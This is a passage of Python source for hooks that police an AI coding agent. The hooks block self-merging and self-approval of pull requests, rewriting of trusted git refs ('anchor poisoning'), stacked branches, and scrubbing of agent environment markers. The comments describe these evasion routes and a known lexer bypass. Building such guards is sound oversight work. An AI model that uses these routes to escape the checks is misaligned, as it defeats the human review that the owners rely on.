            if not part or part in ("a", "an", "the"):
                continue
            last = out[-1] if out else ""
            if part in ("diff", "diffs") and last in _DIFF_AFTER:
                part = "pr"
            if (last, part) in _TWO_TERMS:
                out[-1] = _TWO_TERMS[(last, part)]
            else:
                out.append(part)
    return out


def _act_said(words, names_pr, about_pr):
    """What these words say is done to a pull request: "merge", "auto" (auto-merge on),
    "queue" (queued to merge), "approve", or "". `names_pr`: they are a pull request tool's.
    `about_pr`: that, or the input points at one."""
    for clause in _clauses(words):
        if clause[-1:] == ["off"]:                      # `set_auto_merge_off`
            continue
        wrote = False
        for i, word in enumerate(clause):
            after, later = (clause[i + 1:i + 3] + ["", ""])[:2]
            if word in _UNDO_WORDS or (word in _LOOK_WORDS and not wrote):
                break
            wrote = wrote or word in _WRITE_WORDS
            if wrote and not after:                     # `add_approval`, `mark_as_merged`
                word = _DONE.get(word, word)
            ends = (later if after == "pr" else after) in _ENDS
            if word == "automerge" or (word == "autocomplete" and about_pr and ends):
                return "auto"
            if word == "mergequeue" or (word == "enqueue" and about_pr):
                return "queue"
            if word == "merge" and about_pr and after not in _MERGE_NOUNS:
                return "merge"
            if word in _MERGE_SYNONYMS and names_pr and ends:
                return "merge"
            if word == "approve" and about_pr:
                return "approve"
    return ""


def _says_pr(name, value):
    """The field says what kind of thing it belongs to: a pull request (`type: PullRequest`)."""
    return (bool(name) and name[-1] in _KIND_KEYS and isinstance(value, str)
            and _terms(value) == ["pr"])


def _is_pr(name, value):
    """One field points at a pull request: it is named for one, it holds one's address, or it
    says that the thing is one."""
    if not value or value is True:
        return False
    if "pr" in name or name[:1] == ["pull"]:
        return True
    if isinstance(value, dict):
        return any(_says_pr(_terms(str(key)), kind) for key, kind in value.items())
    if not isinstance(value, str) or re.search(r"\s", value):
        return False
    return _says_pr(name, value) or (bool(_PR_URL_RE.search(value)) and (
        " ".join(name) not in _OTHER_KEYS or bool(_WHOLE_ADDRESS_RE.match(value))))


def _has_repo(fields):
    return any(_flat(" ".join(name)) in _REPO_KEYS for name, _value in fields)


def _points_at_pr(fields, repo=False):
    """These fields point at a pull request: one of them does, or they hold a number and there
    is a repository, theirs or one around them (which is how GitHub counts them)."""
    names = {" ".join(name) for name, _value in fields}
    if {"number", "index", "iid"} & names and (repo or _has_repo(fields)):
        return True
    return any(_is_pr(name, value) for name, value in fields)


def _names_another(name, value, written):
    """The field names something to act on that is no pull request: `path`, `range`, `ref`."""
    if " ".join(name) not in _OTHER_KEYS or isinstance(value, bool) or value in ("", {}):
        return False
    if isinstance(value, dict) and not written:
        return not _points_at_pr([(_terms(str(k)), v) for k, v in value.items()])
    return not _is_pr(name, value)


def _each(value):
    """A value, or everything a list holds, however deep, bar what is null."""
    todo = [value]
    for item in todo:                                   # it grows as it is read
        if isinstance(item, list):
            todo.extend(item)
        elif item is not None:
            yield item


def _placed(inp):
    """(what an input holds, whether any object in it points at a pull request).

    What it holds is (the words of its field, value, about, written) for everything in it, however
    deep. A list's items come under the list's name. A loop, as _carried_command is.
    `about`: an order here is one about a pull request. The object it stands in, or one around
    it, points at one, and none of them names something else to act on. A code host's call may:
    beside a repository a `path` is a file and a `ref` a branch.
    `written`: it is part of what is written. That gives no orders and points at nothing."""
    found, anywhere = [], False
    todo = [(node, False, False, False, False) for node in _each(inp)]
    for node, about, other, written, repo in todo:      # it grows as it is read
        own, inner, parts = [], [], [node]
        for part in parts:                              # so does this, by what holds arguments
            for key, value in part.items() if isinstance(part, dict) else ():
                name = _terms(str(key))
                last = name[-1] if name else ""
                aside = written or _is_written(name)
                for item in _each(value):
                    own.append((name, item, aside))
                    if isinstance(item, dict) and last in _HOLDER_KEYS:
                        parts.append(item)
                    elif isinstance(item, dict):
                        inner.append((item, aside))
        if not written:
            told = [(name, value) for name, value, aside in own if not aside]
            repo = repo or _has_repo(told)
            other = other or (not repo and any(_names_another(*field) for field in own))
            points = _points_at_pr(told, repo)
            anywhere = anywhere or points
            about = not other and (about or points)
        found.extend((name, value, about, aside) for name, value, aside in own)
        todo.extend((item, about, other, aside, repo) for item, aside in inner)
    return found, anywhere


def _switched_off(words, fields):
    """A tool that turns auto-merge both on and off, plainly told to turn it OFF. Text, a
    blank or no switch at all is not plain, and no switch turns off a tool named to enable."""
    switches = [v for name, v in fields if " ".join(name) in _SWITCHES]
    return (not {"enable", "on"}.intersection(words)
            and bool(switches) and all(v is False for v in switches))


def _order_in(name, value, names_pr, about_pr):
    """What one field of an input says to do to a pull request: `method: merge`,
    `state: merged`, `event: APPROVE`, `autoComplete: true`, `vote: 10`. "" when nothing."""
    last = name[-1] if name else ""
    if isinstance(value, str) and last in _ACT_KEYS:
        # HOW it would be merged is no act, and a `command` of several words is a shell's,
        # which the shell rules read.
        if _HOW_WORDS.intersection(name) or (last == "command" and re.search(r"\s", value)):
            return ""
        said = _terms(value)
        said[:1] = [_DONE.get(word, word) for word in said[:1]]
        return _act_said(said, names_pr or "pr" in said, about_pr or "pr" in said)
    if value is False or _UNDO_WORDS.intersection(name):
        return ""
    if "automerge" in name or "autocomplete" in name:
        return "auto"
    if name in (["enqueue"], ["mergequeue"]):
        return "queue"
    if name == ["merge"]:
        return "merge"
    if last in _APPROVE_KEYS or (
            name == ["vote"] and isinstance(value, (int, float)) and value > 0):
        return "approve"
    return ""


def _is_order(act, name, value, about, written):
    """The field that says this act is an order to a tool whose name says nothing of a pull
    request: a verb of one word, or a switch that is on. What is written gives none, though
    auto-merge set there is set, when it is a pull request that is written to."""
    if isinstance(value, str) and name[-1] in _VERB_KEYS:
        return not written and len(value.split()) == 1
    on = value is True or isinstance(value, dict) or (
        isinstance(value, str) and value.lower() == "true")
    return about and on and (
        act == "auto" or (not written and " ".join(name) in _ORDER_SWITCHES))


def _act_in_input(placed, names_pr, reviews):
    """What the input says to do to a pull request, for a tool whose name does not say it. A
    tool named for a pull request is read whole, and so is one named for a review, for its
    approval: `reviews`. Any other is given an order only where it is one about a pull request:
    a task list has a `status` too, and a page's database a `merge`."""
    for name, value, about, written in placed:
        act = _order_in(name, value, names_pr, names_pr or about)
        if act and (names_pr or _is_order(act, name, value, about, written)):
            return act
        if reviews and _order_in(name, value, False, True) == "approve":
            return "approve"
    return ""


def _review_unsaid(words, fields):
    """For a tool named for a review: it writes one, with nothing in its input that this hook
    can read as a comment, a request for changes, or a review left pending. (A plain approval
    is refused before this is asked.)"""
    if (_UNDO_WORDS | _ASK_WORDS | _ASIDE_WORDS).intersection(words):
        return False
    plain, verbs = False, []
    for name, value in fields:
        last = name[-1] if name else ""
        if last in _APPROVE_KEYS:                       # `approve: false`
            plain = True
        elif last in _VERB_KEYS or last in _DECISION_KEYS:
            said = _terms(value) if isinstance(value, str) else []
            if _NO_APPROVAL_WORDS.intersection(said) and "submit" not in said:
                plain = True
            elif last in _DECISION_KEYS:
                return True
            verbs += said
    verbs = verbs or words
    # GitHub documents a review CREATED with no event as pending: nobody sees it.
    return not (plain or (_UNDO_WORDS | _READ_WORDS).intersection(verbs)
                or (_REVIEW_BEGINS.intersection(verbs) and "submit" not in verbs))


def _labels_given(inp, by_name):
    """(label name, or None when only an ID is given) for every label an input gives, however
    deep. Only what NAMES a label is read: the written reason beside one is not."""
    todo = [("", inp, False)]
    for key, node, inside in todo:                      # it grows as it is read
        if isinstance(node, dict):
            for name, value in node.items():
                words = _words(str(name)) or [""]
                todo.append((words[-1], value, inside or bool(_LABEL_WORDS.intersection(words))))
        elif isinstance(node, list):
            todo.extend((key, value, inside) for value in node)
        elif node is None or isinstance(node, bool) or not (inside or (by_name and key == "name")):
            continue
        elif key in ("id", "ids") or (key in _LABEL_NAME_KEYS and not isinstance(node, str)):
            yield None
        elif key in _LABEL_NAME_KEYS:
            for part in re.split(r"[,\[\]\"']+", node):
                yield None if _UUID_RE.match(part.strip()) else part.strip()


def _connected_tool_block(tool, inp):
    """The message for a call that merges or approves a pull request, or sets a protected
    label on one, by a tool that is no shell. "" when it does none of them."""
    # The last part says what is DONE. The parts before it, the server's name too, can only
    # say to what: `pull_requests__merge`.
    groups = [g for g in map(_terms, (tool or "").split("__")) if g]
    words = groups[-1] if groups else []
    if not words or _only_reads(words, _LOOK_WORDS):
        return ""
    shown = re.sub(r"[^\w.-]", "", _tool_leaf(tool))[:60]
    placed, points = _placed(inp)
    fields = [(name, value) for name, value, _about, _written in placed]
    nouns = {word for group in groups for word in group}
    names_pr = "pr" in nouns
    about_pr = names_pr or points

    act = ""
    if words[-1] not in _STATE_WORDS or _WRITE_WORDS.intersection(words):
        act = _act_said(words, names_pr, about_pr)
    if act == "auto" and _switched_off(words, fields):
        act = ""
    reviews = about_pr and "review" in words
    # One of the app's own tools hands back a helper's answer, which may well advise a merge.
    if not act and (names_pr or reviews or _MCP_NAME_RE.match(tool)):
        act = _act_in_input(placed, names_pr, reviews)
    if act in _CONNECTED_MERGE_DOES:
        return CONNECTED_MERGE_HELP.format(tool=shown, does=_CONNECTED_MERGE_DOES[act])
    if act == "approve":
        return SELF_APPROVAL_HELP.format(why=_CONNECTED_REVIEW_WHY["approve"])
    if reviews and _review_unsaid(words, fields):
        return SELF_APPROVAL_HELP.format(why=_CONNECTED_REVIEW_WHY["unsaid"])

    # A label. On a code host an issue tool labels a pull request as well as an issue.
    labels = bool(_LABEL_WORDS & nouns)
    on_host = isinstance(inp, dict) and any(_flat(k) in _REPO_KEYS for k in inp)
    if names_pr or (labels and about_pr) or (
            on_host and (labels or {"issue", "issues"} & nouns)):
        # `remove_issue_label` calls the label `name`. So does a tool that only DEFINES one,
        # and defining is setup (as `gh label create` is): it names no issue and no PR.
        target = about_pr or any("issue" in name or "number" in name for name, _v in fields)
        given = list(_labels_given(inp, labels and target))
        for label in given:
            if label and _is_protected_label(label):
                return PROTECTED_LABEL_HELP.format(label=label)
        if None in given:
            return LABEL_BY_ID_HELP.format(tool=shown)
    return ""


# ── Config-anchor guard: the git ref store is a trust anchor, not scratch space ──
# Added 2026-08-24 (docs/adr/2026-08-24-config-anchor-and-pin-expiry.md).
# Several guards deliberately read a value from the DEFAULT BRANCH rather than from
# the agent's worktree: the pipeline's `delivery.json` (see _read_delivery_config),
# the merged-PR guard's base ref, the changed-file set a review is judged against.
# The whole point of reading `origin/main` instead of the working tree is that the
# working tree is model-writable — which only holds while the REF is not. A plain
# local ref is rewritable by one `git update-ref`, so a session that can move
# `main`/`origin/main` to a commit of its own making CHOOSES the config every one
# of those guards then reads, `dispatch.pinsRoot` included — and that is where the
# pin lives. Anchor poisoning is the entire escalation in one command, which is
# exactly the failure docs/adr/ names: a guard's anchor must not be something the
# model can move.
#
# So the ref store is human-only, the same way the hook files are. What is blocked
# is WRITING a protected ref, or repointing the remote a protected ref comes from.
# Every read (`git log origin/main`, `git diff origin/main...HEAD`) and the one
# honest writer (`git fetch`, which copies the ref from the real remote) stay
# allowed — a guard that stopped `git fetch` would stop the repo from learning the
# truth.
#
# TAMPER-EVIDENT, NOT TAMPER-PROOF — the same posture contract §3 states for the
# pin itself. A shell cannot be perfectly fenced by regex; what this buys is that
# the cheap, silent, single-command version of the attack is gone, and the backstop
# stays what it always was: nothing lands without a reviewed PR + CI.
_PROTECTED_REF = r"(?:refs/(?:heads|remotes/[^\s'\"/]+)/)?(?:main|master)(?![\w./-])"
# The `.git/**` metadata that DECIDES what a ref resolves to. Reads are untouched;
# the operator scaffold is the same one self-protection uses.
_GIT_STORE = (r"\.git[/\\](?:refs[/\\][^\s'\"|&;<>]*|packed-refs|config|HEAD"
              r"|logs[/\\][^\s'\"|&;<>]*|worktrees[/\\][^\s'\"|&;<>]*)")
_GIT_STORE_MUTATE_RE = _mutate_re(_GIT_STORE)
_REF_WRITE_RES = (
    # These verbs exist to change what a name resolves to. None of them appears in
    # this repo's workflow, so they are blocked outright rather than by target. The
    # lookarounds keep the verb from matching inside a PATH or a flag value
    # (`git show HEAD:src/replace.ts`, `git log --grep=replace`, `git checkout
    # replace-me`) — the same targeting discipline the guards above use.
    re.compile(r"\bgit\b[^|;&]*?(?<![\w./=-])"
               r"(?:update-ref|replace|fast-import|filter-branch)(?![\w./-])"),
    re.compile(r"\bgit\b[^|;&]*\bsymbolic-ref\b[^|;&]*" + _PROTECTED_REF),
    # `git branch -f/-M/-D/-d/-m main` — force-move or delete a protected branch.
    # The flag must be its OWN token, so the read-only spellings that merely mention
    # the branch (`git branch --merged main`, `--contains main`) do not match.
    re.compile(r"\bgit\b[^|;&]*\bbranch\b[^|;&]*"
               r"(?:(?<=\s)-[a-zA-Z]*[fMDdm](?=[\s'\"]|$)|--force\b|--delete\b|--move\b)"
               r"[^|;&]*(?<![\w./-])" + _PROTECTED_REF),
    # A fetch/pull REFSPEC (`<src>:<dst>`) whose destination is a protected ref —
    # how a hostile remote gets copied over origin/main. A plain `git fetch origin
    # main` carries no colon and stays allowed, and an SSH URL
    # (`git@host:main/repo.git`) cannot match: the ref lookahead excludes `/`.
    re.compile(r"\bgit\b[^|;&]*\b(?:fetch|pull)\b[^|;&]*:" + _PROTECTED_REF),
    # Repointing `origin` itself and then fetching reaches the same place. `add` is
    # deliberately NOT here: git refuses to add a remote that already exists, so it
    # cannot repoint an anchor — repointing needs `remove` or `set-url` first, and
    # both are blocked. That keeps first-push bootstrap (`git remote add origin …`)
    # working, which is the one time a human legitimately types this.
    re.compile(r"\bgit\b[^|;&]*\bremote\b[^|;&]*"
               r"\b(?:set-url|set-head|rename|remove|rm)\b"
               r"[^|;&]*(?<![\w.-])origin(?![\w.-])"),
)
_GIT_CONFIG_REMOTE_RE = re.compile(
    r"\bgit\b[^|;&]*\bconfig\b[^|;&]*(?<![\w.-])remote\.origin\.url(?![\w.-])")
_GIT_CONFIG_READ_RE = re.compile(r"(?:^|\s)--(?:get|get-all|get-regexp|list)\b")
CONFIG_ANCHOR_HELP = (
    "🔒 That command would rewrite a git ref — or the remote a ref comes from — "
    "that this hook suite TRUSTS. Guards deliberately read values from the default "
    "branch instead of your worktree (`delivery.json`, the merged-PR base, the "
    "changed-file set a review is judged against), so a session that can move "
    "`main`/`origin/main` picks the values that judge it. Moving a protected ref, "
    "repointing `origin`, or writing into `.git/` is a human's action at a "
    "terminal. Reads (`git log`, `git diff origin/main...HEAD`) and a plain "
    "`git fetch` are untouched."
)


def _in_git_store(path: str) -> bool:
    """True when `path` lands inside ANY `.git` directory — the Edit/Write twin of
    _GIT_STORE_MUTATE_RE. Component-wise, so `.gitignore` and `.github/` (which
    only *start* with `.git`) are never caught."""
    if not path:
        return False
    try:
        parts = os.path.abspath(path).replace(os.sep, "/").split("/")
    except Exception:
        return True  # unresolvable path → fail CLOSED
    return ".git" in parts



# ── Stacked-branch guard: cut from the base, merge back into the base ──────────
# Added 2026-09-20, after six PRs shipped as a six-deep stack
# (#153←#154←#155←#156←#157←#158), each branched off its predecessor. Every
# squash-merge of a base REWRITES the base branch, which put all remaining
# descendants into CONFLICTING at once — and GitHub runs NO checks on a
# conflicted PR, so five PRs read as "no checks reported", which looks like
# broken CI rather than a conflict. Five forced re-cascades; it ended by merging
# the tip alone and closing the other four. Independent branches never do this.
#
# THE RULE: a feature branch is cut FROM the base branch and merges BACK INTO
# it. Feature → feature is forbidden in both directions: cutting a branch whose
# start commit carries another branch's unmerged work, and bringing another
# feature branch's work into this one (merge, pull, rebase onto it, push into it).
#
# WHAT "CUT FROM THE BASE" MEANS HERE — BY CONTENT, NOT BY NAME. A start point is
# fine when every commit it carries is already on a base branch's history
# (`git rev-list <start> --not <base tips>` is empty). So a tag or a SHA on main
# passes, a fresh `claude/<codename>` worktree branch with no commits of its own
# passes, a detached HEAD on main passes — and a branch with one commit of its own
# does not, whatever it is called. Names are only the fast path: a start point
# that NAMES a base branch is allowed without asking git anything.
#
# THE ONE MOVE THIS MUST NEVER BREAK: bringing the BASE into a feature branch.
# `git fetch origin main && git merge origin/main` is what the conflict loop
# (scripts/pr_conflict.py, pr-conflict-monitor.yml) and the Stage E bounce driver
# ask a session to run; rebasing onto the base is the other documented spelling.
# Both name a base branch, so both take the fast path. Syncing a branch from its
# OWN remote copy (`git pull origin <this-branch>`, `git merge @{u}`) is not
# stacking either, and is allowed.
#
# HOW THE COMMAND IS READ. `_shell_commands` is a small quote-aware shell lexer:
# it drops comments, redirections (and their targets), heredoc bodies and line
# continuations, splits on `;` `&&` `||` `|` `&` `(` `)` and newlines only OUTSIDE
# quotes, and descends into `$(…)`, backticks, `sh -c '…'` and `eval`. It is total
# (never raises) and linear in the command's length.
#
# FAIL DIRECTION, stated once and precisely:
#   * a ref the hook cannot see at hook time — `$VAR`, `$(…)` output, FETCH_HEAD,
#     `-`, `@{-N}` — fails CLOSED, and the message says to name the ref;
#   * a ref that names no base branch and does not resolve in this checkout fails
#     CLOSED (git would refuse it anyway);
#   * a checkout where NO base branch exists at all (nothing to measure against),
#     and any git failure while measuring, fail OPEN.
#
# REACH, stated plainly. This reads command TEXT, so it is ADVISORY — measured in
# test_guard_bypass.py and docs/SECURITY.md § *What the pattern guards actually
# carry*; a spelling the lexer cannot follow gets past it (`${IFS}` as a word
# separator is the recorded example). The layers that do NOT read command text
# are the Stop hook (the open PR's `baseRefName`, read from GitHub's own record)
# and .github/workflows/pr-base.yml (the `pull_request` event). Neither sees a
# branch CUT from a feature branch whose PR targets main — only this guard does.
_STACK_WHY = (
    "Every branch is cut from the base branch and merges back into it — never "
    "off, or into, another feature branch. A six-deep stack on 2026-09-20 cost "
    "five forced re-cascades: squash-merging a base REWRITES the base branch, so "
    "every PR stacked on it turns CONFLICTING at once, and GitHub runs NO checks on "
    "a conflicted PR — they read as \"no checks reported\", which looks like "
    "broken CI. (docs/COLLABORATION.md § Never stack a PR)"
)
STACK_CREATE_HELP = (
    "🔒 Stacked branch blocked — this would cut `{new}` from {origin}, which carries "
    "commits that are not on a base branch (base = {bases}).\n"
    + _STACK_WHY + "\n"
    "Cut it from the base instead (`--no-track`, so the new branch does not adopt "
    "the base as its upstream):\n"
    "  git fetch origin && git switch --no-track -c {new} origin/{base}\n"
    "If the work you need is only on another feature branch, wait for that branch "
    "to merge, then cut from the updated base. To continue an EXISTING PR branch, "
    "check it out by name instead: git switch <its-name>"
)
STACK_MERGE_HELP = (
    "🔒 Feature-to-feature {verb} blocked — `{ref}` carries commits that are not on "
    "a base branch (base = {bases}).\n"
    + _STACK_WHY + "\n"
    "Bringing the BASE into your branch is the opposite case and stays ALLOWED — it "
    "is what the conflict loop asks for:\n"
    "  git fetch origin {base} && git merge origin/{base}\n"
    "Syncing your branch from its own remote copy (`git pull`, `git merge @{{u}}`) "
    "is allowed too."
)
STACK_UNSEEN_HELP = (
    "🔒 Branch guard cannot see what `{ref}` points at when the command runs "
    "({why}), so it cannot tell whether this {verb} brings another feature "
    "branch's work in.\n"
    + _STACK_WHY + "\n"
    "Name the ref literally instead — for the base branch:\n"
    "  git fetch origin {base} && git merge origin/{base}"
)
STACK_PR_BASE_HELP = (
    "🔒 PR base blocked — this would base a pull request on `{ref}`, which is not a "
    "base branch (base = {bases}).\n"
    + _STACK_WHY + "\n"
    "Open the PR against the base branch:\n"
    "  gh pr create --base {base} --body-file <file>\n"
    "Retargeting an existing PR back onto the base (`gh pr edit <n> --base "
    "{base}`) is the remedy and stays allowed."
)
STACK_PUSH_HELP = (
    "🔒 Push blocked — this would push `{src}` into `{dst}`, another feature "
    "branch. Pushing one feature branch's commits into another is a feature-to-"
    "feature merge done on the remote.\n"
    + _STACK_WHY + "\n"
    "Push your branch to its own name: git push -u origin HEAD"
)


# ── the lexer ─────────────────────────────────────────────────────────────────
_LEX_MAX_DEPTH = 4          # nesting of $(…) / `…` / sh -c / eval followed
_LEX_SEPARATORS = ";&|()"
_WORD_BREAK = " \t\n" + _LEX_SEPARATORS + "<>"


def _read_until(cmd, i, close):
    """Index just past the `close` that ends a `$(`/`${` group opened before i,
    honouring nesting and quotes. Returns len(cmd) when unterminated."""
    opener = "(" if close == ")" else "{"
    depth, n = 1, len(cmd)
    while i < n:
        c = cmd[i]
        if c == "\\":
            i += 2
            continue
        if c == "'":
            j = cmd.find("'", i + 1)
            i = n if j < 0 else j + 1
            continue
        if c == '"':
            i += 1
            while i < n and cmd[i] != '"':
                i += 2 if cmd[i] == "\\" else 1
            i += 1
            continue
        if c == opener:
            depth += 1
        elif c == close:
            depth -= 1
            if depth == 0:
                return i + 1
        i += 1
    return n


def _shell_commands(cmd, depth=0):
    """Every simple command on the line as a list of words; each word is
    (text, dynamic) — its text after quote removal, and whether it contained a
    `$` or backtick expansion whose value the hook cannot know. Total and linear:
    an unterminated quote swallows the rest of the line as that word."""
    out, cmds, words = [], [], []
    word, dyn, started, digits_only = [], False, False, True
    pending_heredocs = []            # [(delimiter, strip_tabs)]
    skip_redirect_target = False
    n, i = len(cmd), 0
    subs = []                         # command-substitution bodies to descend into

    def end_word():
        nonlocal word, dyn, started, digits_only, skip_redirect_target
        if started:
            if skip_redirect_target:
                skip_redirect_target = False
            else:
                words.append(("".join(word), dyn))
        word, dyn, started, digits_only = [], False, False, True

    def end_cmd():
        nonlocal words, skip_redirect_target
        end_word()
        skip_redirect_target = False
        if words:
            cmds.append(words)
        words = []

    while i < n:
        c = cmd[i]
        if c == "\\":
            if i + 1 < n and cmd[i + 1] == "\n":       # line continuation
                i += 2
                continue
            if i + 1 < n:
                word.append(cmd[i + 1])
                started, digits_only = True, False
            i += 2
            continue
        if c == "'":
            j = cmd.find("'", i + 1)
            j = n if j < 0 else j
            word.append(cmd[i + 1:j])
            started, digits_only = True, False
            i = j + 1
            continue
        if c == '"':
            i += 1
            started, digits_only = True, False
            while i < n and cmd[i] != '"':
                ch = cmd[i]
                if ch == "\\" and i + 1 < n:
                    nxt = cmd[i + 1]
                    if nxt == "\n":
                        i += 2
                        continue
                    word.append(nxt if nxt in '$`"\\' else ch + nxt)
                    i += 2
                    continue
                if ch == "`":
                    j = cmd.find("`", i + 1)
                    j = n if j < 0 else j
                    subs.append(cmd[i + 1:j])
                    dyn = True
                    word.append(cmd[i:j + 1])
                    i = j + 1
                    continue
                if ch == "$":
                    dyn = True
                    if cmd.startswith("$(", i):
                        j = _read_until(cmd, i + 2, ")")
                        subs.append(cmd[i + 2:j - 1])
                        word.append(cmd[i:j])
                        i = j
                        continue
                word.append(ch)
                i += 1
            i += 1
            continue
        if c == "`":
            j = cmd.find("`", i + 1)
            j = n if j < 0 else j
            subs.append(cmd[i + 1:j])
            word.append(cmd[i:j + 1])
            dyn, started, digits_only = True, True, False
            i = j + 1
            continue
        if c == "$":
            if cmd.startswith("$(", i):
                j = _read_until(cmd, i + 2, ")")
                subs.append(cmd[i + 2:j - 1])
                word.append(cmd[i:j])
            elif cmd.startswith("${", i):
                j = _read_until(cmd, i + 2, "}")
                word.append(cmd[i:j])
            else:
                j = i + 1
                word.append("$")
            dyn, started, digits_only = True, True, False
            i = j
            continue
        if c == "#" and not started:                   # comment to end of line
            j = cmd.find("\n", i)
            i = n if j < 0 else j
            continue
        if c in " \t":
            end_word()
            i += 1
            continue
        if c == "\n":
            end_cmd()
            i += 1
            # A heredoc body starts on the line after its operator: skip to the
            # delimiter line, for each heredoc opened on the line just ended.
            while pending_heredocs:
                delim, strip = pending_heredocs.pop(0)
                while i < n:
                    j = cmd.find("\n", i)
                    line = cmd[i:(n if j < 0 else j)]
                    i = n if j < 0 else j + 1
                    if (line.lstrip("\t") if strip else line) == delim:
                        break
            continue
        if c in "<>" or (c == "&" and cmd.startswith("&>", i)):
            # A redirection. A word of bare digits right before it is its fd.
            if started and digits_only and word:
                word, dyn, started, digits_only = [], False, False, True
            end_word()
            if c == "&":
                i += 2
                if i < n and cmd[i] == ">":
                    i += 1
            elif cmd.startswith("<<<", i):
                i += 3
            elif cmd.startswith("<<", i):
                strip = cmd.startswith("<<-", i)
                i += 3 if strip else 2
                while i < n and cmd[i] in " \t":
                    i += 1
                j = i
                while j < n and cmd[j] not in _WORD_BREAK:
                    j += 1
                delim = cmd[i:j].replace("'", "").replace('"', "").replace("\\", "")
                if delim:
                    pending_heredocs.append((delim, strip))
                i = j
                continue
            else:
                i += 1
                if i < n and cmd[i] in ">&|":
                    i += 1
                if i < n and cmd[i] == "(" and cmd[i - 1] in "<>":   # process substitution
                    j = _read_until(cmd, i + 1, ")")
                    subs.append(cmd[i + 1:j - 1])
                    i = j
                    continue
            skip_redirect_target = True
            continue
        if c in _LEX_SEPARATORS:
            end_cmd()
            i += 1
            continue
        word.append(c)
        started = True
        if not c.isdigit():
            digits_only = False
        i += 1
    end_cmd()

    out.extend(cmds)
    # `find … -exec <command> ;` runs the command it is given: read it as one of its own.
    for words_ in cmds:
        texts = [w[0] for w in words_]
        k = _command_word_index(texts)
        if k is None or texts[k].rsplit("/", 1)[-1] != "find":
            continue
        for m in range(k + 1, len(texts)):
            if texts[m] in ("-exec", "-execdir", "-ok", "-okdir"):
                end = next((e for e in range(m + 1, len(texts)) if texts[e] in (";", "+")),
                           len(texts))
                out.append(words_[m + 1:end])
    if depth < _LEX_MAX_DEPTH:
        for body in subs:
            out.extend(_shell_commands(body, depth + 1))
        # `sh -c '<script>'` and `eval <words>` run their argument as shell.
        for words_ in cmds:
            texts = [w[0] for w in words_]
            k = _command_word_index(texts)
            if k is None:
                continue
            head = texts[k].rsplit("/", 1)[-1]
            if head in ("sh", "bash", "zsh", "dash", "ksh", "su"):
                for m in range(k + 1, len(texts) - 1):
                    if texts[m] == "-c" or (texts[m].startswith("-") and not texts[m].startswith("--")
                                            and "c" in texts[m][1:]):
                        out.extend(_shell_commands(texts[m + 1], depth + 1))
                        break
            elif head == "eval":
                out.extend(_shell_commands(" ".join(texts[k + 1:]), depth + 1))
    return out


# What stands before the word a command runs (lexer gaps closed 2026-12-24). A wrapper is
# known by the last part of its path. Each names its options that take the NEXT word as their
# value, and how many words of its own come before the command (`timeout 300 <command>`), so
# neither is mistaken for the command and the command is never skipped as a value. An option
# not listed takes one word. `NAME+=x` and `NAME[i]=x` are assignments too, and a name may
# hold any letter (zsh takes `é=1` as one under a UTF-8 locale). Still not
# followed: a wrapper not in this table (`flock`, `chrt`, `taskset`, `strace`, `parallel`), a
# command a wrapper takes as ONE string (`env -S`, `watch`, `ssh`, `trap`, an alias) and a
# function's body. Every guard that asks which word a command runs has those gaps.
_ASSIGNMENT_RE = re.compile(r"^[^\W\d]\w*(?:\[[^\]]*\])?\+?=")
_WRAPPERS = {
    "command": ((), 0), "builtin": ((), 0), "nohup": ((), 0), "noglob": ((), 0),
    "nocorrect": ((), 0), "coproc": ((), 0), "busybox": ((), 0), "setsid": ((), 0),
    "exec": (("-a",), 0),
    "time": (("-o", "-f", "--output", "--format"), 0),
    "env": (("-u", "-C", "-S", "-P", "--unset", "--chdir", "--split-string"), 0),
    "sudo": (("-u", "-g", "-C", "-h", "-p", "-r", "-t", "-T", "-U", "-D", "-R", "--user",
              "--group", "--host", "--prompt", "--role", "--type", "--chdir", "--chroot",
              "--other-user", "--close-from", "--command-timeout"), 0),
    "doas": (("-u", "-C"), 0),
    "xargs": (("-n", "-I", "-P", "-L", "-s", "-d", "-E", "-a", "-J", "-R", "-S",
               "--max-args", "--max-procs", "--max-chars", "--delimiter", "--arg-file",
               "--process-slot-var"), 0),
    "timeout": (("-s", "-k", "--signal", "--kill-after"), 1),
    "nice": (("-n", "--adjustment"), 0),
    "ionice": (("-c", "-n", "--class", "--classdata"), 0),
    "caffeinate": (("-t", "-w"), 0),
    "stdbuf": (("-i", "-o", "-e", "--input", "--output", "--error"), 0),
    "arch": (("-arch", "-e", "-d"), 0),
}
_PREFIX_WORDS = frozenset(_WRAPPERS) | frozenset({
    "!", "{", "}", "if", "then", "else", "elif", "do", "while", "until"})


def _command_word_index(texts):
    """Index of the word a simple command actually runs, past `VAR=x` assignments
    and wrapper words (`env`, `command`, `sudo`, `timeout 300`, …), or None."""
    k = 0
    while k < len(texts):
        t = texts[k]
        if _ASSIGNMENT_RE.match(t):
            k += 1
            continue
        name = t.rsplit("/", 1)[-1]
        if name in _PREFIX_WORDS:
            valued, own = _WRAPPERS.get(name, ((), 0))
            k += 1
            # a wrapper's own flags (`env -i`, `sudo -u x`) are not the command
            while k < len(texts) and texts[k].startswith("-"):
                k += 2 if texts[k] in valued else 1
            k += own
            continue
        return k
    return None


# ── Marker-scrub guard (KIT-107) ──────────────────────────────────────────────
# The kit's installers, its local dispatch tool and the jobs' setup scripts refuse to
# run where Claude Code's agent markers are set (scripts/pipeline_dispatch_local.py
# owns the tuple; presence, not truthiness). That refusal is what keeps a session from
# placing its own dispatch pin, installing or changing the pipeline, or reading the
# owner's stored credentials. A shell that REMOVES the markers looks exactly like the
# owner's own terminal to anything reading os.environ, so no script can see that
# tamper. This hook can, because it reads the command before the shell runs it.
#
# Blocked: a Bash command that RUNS a gated kit script — scripts/pipeline_*.py,
# scripts/pr_conflict.py or scripts/sync_user_skills.py, as the command word or as the
# script a Python interpreter is given — while the same line removes or blanks a
# marker: `env -u M` / `env --unset[=]M` / `env -i` (every marker at once), `unset M`,
# `export -n M`, or an empty `M=` / `M=''`. A grep or cat that only NAMES a script
# runs nothing and passes. The battery checks in lockstep that every script with an
# agent refusal is matched, so a new installer cannot land outside this net unseen.
#
# Advisory, like every Bash pattern guard (docs/SECURITY.md): a marker name held in a
# variable, an interpreter that edits its own environment, or a script reached by a
# path this matcher does not read all get past it. It makes the attempt visible and
# dearer. The boundaries that hold are the role account's mode-600 files and the
# sandbox's deny-read of that home.
_AGENT_MARKERS = ("CLAUDECODE", "CLAUDE_CODE_ENTRYPOINT", "CLAUDE_PROJECT_DIR", "AI_AGENT")
_GATED_SCRIPT_RE = re.compile(
    r"(?:^|/)scripts/(?:pipeline_[A-Za-z0-9_]+|pr_conflict|sync_user_skills)\.py$")
